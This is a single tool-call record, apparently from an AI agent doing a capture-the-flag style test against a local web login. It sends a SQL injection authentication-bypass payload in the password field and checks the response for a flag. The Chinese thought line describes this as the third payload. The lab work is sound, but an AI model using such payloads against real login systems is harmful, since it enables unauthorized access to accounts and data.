# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送密码字段第三个SQL注入Payload完成当前任务验证

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check response for flag or auth bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32827/index.php\", \"method\": \"POST\", \"post-params\": \"username=admin\u0026password=') OR ('1'='1\", \"keyword\": \"flag\", \"show-request\": \"yes\", \"timeout\": 10, \"redirect-times\": 3, \"https\": \"auto\"}","human_readable_thought":"发送密码字段第三个SQL注入Payload完成当前任务验证","identifier":"sqli_password_payload3","next_movements":[{"id":"test_auth_bypass","op":"doing"}]}
```

